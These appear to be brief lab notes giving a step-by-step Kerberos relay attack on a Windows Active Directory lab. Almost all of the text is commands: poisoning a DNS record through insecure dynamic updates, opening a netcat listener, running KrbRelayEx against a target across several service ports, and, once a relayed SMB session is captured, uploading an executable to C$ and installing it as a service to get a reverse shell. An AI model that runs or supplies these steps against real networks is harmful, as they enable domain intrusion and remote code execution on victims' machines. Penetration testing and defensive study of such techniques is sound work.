MANUAL: https://www.youtube.com/watch?v=fUqCL_NtVAo

Tools: 
* Krbrelayex-RPC
* adddns

attacker IP - 192.168.212.11
Prepare setup of fake RPC server to listen to the event 
```bash
# replace DNS record using unsecure updates (if enabled)
python3 adddns.py --domain MYLAB.LOCAL --dnsip 192.168.212.21 --hostip 192.168.212.11 --hostname ADCS-MYLAB

# prepare listener
nc -nlvp 12345

#start relay tool, 192.168.212.43 - target 
sudo dotnet ./KrbRelayEx.dll -spn cifs/adcs-mylab.mylab.local -console -redirecthost 192.168.212.43 -redirectports 445,3389,80,443,1433,5985
```

when event happens and we capture interactive shell
```bash
use c$
put /home/andrea/s.exe temp\s.exe
service-create tamarro c:\temp\s.exe
#get reverse  shell
```